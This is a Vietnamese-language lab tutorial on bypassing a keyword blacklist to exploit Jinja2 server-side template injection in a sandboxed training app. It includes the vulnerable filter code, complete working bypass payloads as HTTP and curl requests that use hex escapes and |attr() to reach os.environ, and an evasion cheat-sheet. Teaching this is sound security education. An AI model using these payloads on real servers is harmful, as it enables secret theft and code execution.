# CP2 — Khi filter phản đòn: né bộ lọc blacklist

> **Lab:** `lab01-successful-errors` · **Bề mặt:** ô "Xem trước bình luận" → `GET /safe-render`
> **Thời lượng:** 45–60 phút · **Công cụ:** Burp Repeater (hoặc `curl`)
> **An toàn:** Lab chỉ chạy trên `localhost` trong Docker. Flag là giả. Mọi kỹ thuật ở đây **chỉ dùng trong phạm vi lab này**.
> **Cần trước:** đã hoàn thành CP1 (hiểu Blind SSTI, kênh lỗi `str(e)`, chuỗi leo object tới `os`).
> **Tiếp theo:** phần **vá & chứng minh vá** nằm ở file `CP2b-Va-va-chung-minh.md`.

---

## Đọc trước khi làm: phần này giải quyết gì?

CP1 tấn công một endpoint ngây thơ. CP2 khó hơn: endpoint lần này **có lọc**. File này lo **Màn 1 — Né**: viết lại cùng một ý đồ tấn công sao cho **không một chữ cấm nào lọt vào chuỗi bị bộ lọc quét**.

Hết phần này, bạn phải tự trả lời được **hai câu**:

1. Một blacklist từ khóa thực ra chặn được gì, và nó **mù** ở chỗ nào?
2. Làm sao "cải trang" payload CP1 để filter cho qua nhưng Jinja vẫn chạy đúng?

Giữ nhịp **DỰ ĐOÁN → THỬ → GIẢI THÍCH**: mỗi bước, tự đoán server trả gì trước khi đọc đáp án.

---

## Màn 0 — Chuẩn bị

Vẫn là site MangaVerse, nhưng lần này vào **trang chi tiết một truyện** và tìm ô **"Xem trước bình luận"**. Bật Burp, để Proxy history ghi traffic. Bấm "Xem trước" một bình luận bất kỳ — trong history hiện một endpoint **mới**:

```http
GET /safe-render?content=... HTTP/1.1
Host: localhost:5000
```

Chuột phải → **Send to Repeater** (`Ctrl+R`). Đây là sàn đấu của cả CP2.

---

## Câu hỏi 1 — Endpoint này "có lọc". Nó chặn được gì?

Ở CP1, payload `{{ os }}` rò được ngay. Thử lại đúng như vậy ở đây:

Trong Repeater, đặt `content={{ os }}` rồi **Send**.

> **Bạn dự đoán gì?**
> Nếu `/safe-render` cũng ngây thơ như `/render`, ta lại thấy `500` rò dữ liệu. Nếu nó *có phòng thủ*, phản hồi sẽ khác.

**Kết quả:** `403` với `Blocked: Suspicious content detected!`. Có một lớp lọc chặn ta lại.

Mở `victim/app.py`, xem `/safe-render` lọc kiểu gì:

```python
blacklist = ['_', 'os', 'system', 'popen', 'eval', 'exec',
             'import', 'class', 'subclasses', 'globals']
if any(b in content.lower() for b in blacklist):
    return '<h3>Blocked: Suspicious content detected!</h3>', 403
result = render_template_string(content)          # nếu lọt filter → vẫn SSTI như CP1
```

Đọc kỹ dòng lọc, nó **chỉ làm đúng một việc**: hạ `content` về chữ thường rồi **tìm chuỗi con thô**. Nếu `content` chứa chuỗi `os`, `globals`, hay dấu `_`... thì chặn.

> **Điểm mù nằm ngay đây.** Bộ lọc quét chuỗi **thô** mà người dùng gửi lên. Nhưng chuỗi thô ta gửi và chuỗi mà **Jinja2 thực sự chạy** không nhất thiết giống nhau — Jinja còn phải *giải mã* các escape trước khi chạy. Nếu ta viết `os` theo một cách mà bộ lọc đọc ra "không phải os" nhưng Jinja lại hiểu là `os`, thì filter cho qua còn code vẫn chạy. **Filter và trình thông dịch bất đồng về "chuỗi này thực ra là gì" — đó chính là khe hở.**
>
> (Ghi nhớ ý này: đây đúng là một *parser differential* thu nhỏ — cùng một input, hai thành phần diễn giải khác nhau. Ta sẽ gặp lại nó ở Lab 10.)

> **Kết luận Câu hỏi 1:** blacklist chỉ quét **chuỗi con thô đã lowercased**. Nó không hiểu ngữ nghĩa, không giải mã escape. Nhiệm vụ Màn 1: viết payload sao cho chuỗi thô **sạch chữ cấm**, nhưng sau khi Jinja giải mã thì vẫn là payload CP1.

---

## Câu hỏi 2 — Viết lại payload CP1 sao cho không dính một chữ cấm nào

Đây là phần đáng giá nhất. Ta không "tìm payload mới" — ta **cải trang payload CP1**. Cách làm là soi từng chữ cấm và hỏi: *"chữ này chặn mắt xích nào của CP1, và né bằng gì?"*

Nhắc lại payload CP1: `config.__class__.__init__.__globals__['os'].popen(...)`. Blacklist giết nó ở đâu?

- `_` bị cấm → không viết được `__class__`, `__init__`, `__globals__` (toàn dấu `_`).
- `os`, `globals`, `class` bị cấm → không viết literal các tên này.

Vậy ta cần **ba mẹo**, mỗi mẹo hóa giải một loại chặn:

### Mẹo 1 — Đổi từ "chấm thuộc tính" sang filter `|attr("tên")`

Trong Jinja, `object.thuoc_tinh` viết tương đương là `object|attr("thuoc_tinh")`. Khác biệt sống còn: ở dạng `|attr(...)`, **tên thuộc tính là một chuỗi** — mà chuỗi thì ta *mã hóa* được. Ở dạng chấm, tên thuộc tính là cú pháp cứng, không giấu đi đâu được.

> **Vì sao đổi cú pháp lại cứu được ta?**
> `lipsum.__globals__` bắt buộc gõ `__globals__` với dấu `_` → dính filter ngay. `lipsum|attr("__globals__")` biến `__globals__` thành **giá trị chuỗi** — và giá trị chuỗi thì có thể viết bằng escape hex để qua mắt bộ quét. Cú pháp `|attr()` chính là thứ mở đường cho Mẹo 2.

### Mẹo 2 — Viết tên cấm bằng escape hex `\xNN`

Trong chuỗi Python/Jinja, `\x5f` nghĩa là byte `0x5f` = ký tự `_`, còn `\x6f` = `o`. Điều quan trọng: **Jinja chỉ giải mã các escape này *khi chạy*, tức là SAU khi bộ lọc đã quét xong chuỗi thô.**

Nên ta viết:

| Muốn Jinja hiểu | Viết trong payload | Bộ lọc thấy gì | Có dính blacklist? |
| --- | --- | --- | --- |
| `__globals__` | `"\x5f\x5fgl\x6fbals\x5f\x5f"` | các ký tự `\ x 5 f ...` — không có `_`, chữ `o` trong "globals" bị thay bằng `\x6f` nên không thành chuỗi `globals` | Không |
| `os` | `"\x6fs"` | `\ x 6 f s` — không có chuỗi `os` | Không |

Nói cách khác: **bộ lọc nhìn thấy `\x6f`, còn trình thông dịch nhìn thấy `o`.** Chúng bất đồng, và ta khai thác đúng chỗ bất đồng đó.

### Mẹo 3 — Tuồn giá trị cấm (`FLAG_TASK4`) qua một tham số khác

Payload cần đọc biến môi trường tên `FLAG_TASK4`. Nhưng `FLAG_TASK4` chứa `_` → nếu để trong `content` thì bị chặn. Mẹo: **đừng để nó trong `content`**. Gửi nó qua một tham số URL thứ hai `&key=FLAG_TASK4`, rồi trong payload dùng `request.args.key` để đọc lại ở phía server.

> **Vì sao mẹo này ăn?**
> Bộ lọc chỉ soi `content`. Tham số `key` nằm ngoài tầm quét. Payload trong `content` hoàn toàn sạch chữ cấm; cái tên nhạy cảm được "giao hàng" qua cửa sau và chỉ ráp lại **bên trong server** khi chạy. Đây là bài học rộng hơn hex: **bộ lọc chặn một đường thì dữ liệu đi đường khác.**

### Ghép lại

Một chi tiết nhỏ: ta dùng `lipsum` thay cho `config` làm điểm xuất phát. `lipsum` là một *hàm* toàn cục của Jinja, nên `lipsum|attr("__globals__")` chạm thẳng tới globals của module — ngắn hơn chuỗi `config.__class__.__init__` của CP1 (khỏi phải leo qua class rồi mới tới hàm).

Payload hoàn chỉnh (URL-encode phần `content` bằng `Ctrl+U`; giữ `&key=FLAG_TASK4` **ngoài** phần encode):

```http
GET /safe-render?content={{ [].index(lipsum|attr("\x5f\x5fgl\x6fbals\x5f\x5f")|attr("get")("\x6fs")|attr("environ")|attr("get")(request.args.key)) }}&key=FLAG_TASK4 HTTP/1.1
Host: localhost:5000
```

Đọc payload này như một câu: *"lấy `lipsum`, mở `__globals__` của nó, `.get("os")` ra module os, lấy `.environ`, rồi `.get(<tên trong key>)`; bọc tất cả trong `[].index(...)` để ép `ValueError` nhét kết quả vào body 500"* — đúng bộ khung CP1, chỉ khoác áo ngụy trang.

> **Bạn dự đoán gì?** `content` giờ sạch chữ cấm → filter cho qua; Jinja giải mã hex → chạy đúng như CP1 → `[].index` ép lỗi.

**Kết quả:** `500`, body rò `FLAG{BYPASS_F1lt3r_...}` (đuôi theo MSSV nếu bạn có đặt). Tự kiểm tùy chọn: `GET /check/task4?flag=FLAG{BYPASS_F1lt3r_...}` → `✅ CORRECT — task4: +25đ`.

> **Fallback `curl`:**
> ```bash
> curl -sG "http://localhost:5000/safe-render" \
>   --data-urlencode 'content={{ [].index(lipsum|attr("\x5f\x5fgl\x6fbals\x5f\x5f")|attr("get")("\x6fs")|attr("environ")|attr("get")(request.args.key)) }}' \
>   --data-urlencode 'key=FLAG_TASK4'
> ```

Kiểm chứng tự động: `./script.sh run` → `evidence/insecure/summary.json` có `bypassLeak: true`.

> **Kết luận Câu hỏi 2:** blacklist thua vì nó chặn *hình dạng chữ*, không chặn *ý nghĩa*. Ta né bằng ba mẹo — đổi sang `|attr()`, hex hóa tên cấm, tuồn giá trị cấm qua tham số khác — mỗi mẹo phá đúng một loại chặn.

---

## Bài nộp (phần bypass)

Nộp **ảnh Burp Repeater** — cùng một request cho thấy `403` (payload thô bị chặn) **→** `500` rò `FLAG{BYPASS...}` (payload ngụy trang lọt). Kèm **đoạn giải thích "tại sao"** (3–4 câu): blacklist chỉ quét `content` thô nên hex hóa tên thuộc tính + tuồn `FLAG_TASK4` qua `key` là đủ né.

> **Tiêu chí chấm:** một bài chép đúng payload bypass nhưng không chỉ ra được **mỗi mẹo né phá chữ cấm nào** thì chưa đạt. Phần *ánh xạ* quan trọng hơn payload.

> **Đừng đóng Repeater lại.** Request rò `FLAG{BYPASS...}` này chính là "đạn" cho bằng chứng differential ở phần vá (`CP2b`). Giữ nguyên nó trong Repeater để lát bắn sang bản vá.

---

## Câu hỏi thảo luận (phần bypass)

1. Vì sao blacklist gần như luôn thua "không nhận template / xử lý input as data"? Kể ra **ít nhất 3 hướng bypass khác** ngoài hex (gợi ý: unicode, nối chuỗi trong Jinja, ký tự lạ, đổi filter).
2. Chi tiết hơn về "parser differential" ở Câu hỏi 1: bộ lọc và Jinja bất đồng về nghĩa của `\x6f`. Còn thành phần nào khác trong một hệ thực tế (WAF, gateway, proxy) cũng có thể bất đồng kiểu này? (nối sang Lab 10)

---

## Phụ lục A — Cheat-sheet tra cứu nhanh

*Bảng để tra khi làm, không phải để đọc theo trình tự.*

### A.1 — Bản đồ né: mỗi chữ cấm ↔ mỗi mẹo

| Chữ cấm giết mắt xích | Mắt xích CP1 bị chặn | Mẹo né |
| --- | --- | --- |
| `_` | `__globals__`, `__class__`, `__init__` | filter `\|attr("...")` + hex `\x5f` cho mỗi `_` |
| `globals` | `.__globals__` | hex hóa chữ `o`: `gl\x6fbals` → không thành chuỗi `globals` |
| `os` | `['os']` / `.get("os")` | viết `"\x6fs"` → không thành chuỗi `os` |
| `class` | `.__class__` | dùng `lipsum` (hàm global) → khỏi cần `__class__` |
| giá trị `FLAG_TASK4` (có `_`) | tham số đọc env | tuồn qua `&key=FLAG_TASK4`, đọc bằng `request.args.key` |

### A.2 — Cơ chế hex qua mặt bộ lọc

| Ai xử lý chuỗi | Thấy gì | Lúc nào |
| --- | --- | --- |
| Blacklist (`content.lower()`) | các ký tự thô `\ x 6 f` — không có `os`/`globals`/`_` | **trước**, khi request vừa tới |
| Jinja2 (khi render) | đã giải mã: `o`, `_` → thành `os`, `__globals__` | **sau**, lúc chạy template |
| ⇒ Khe hở | hai bên bất đồng về "chuỗi này là gì" | parser differential |
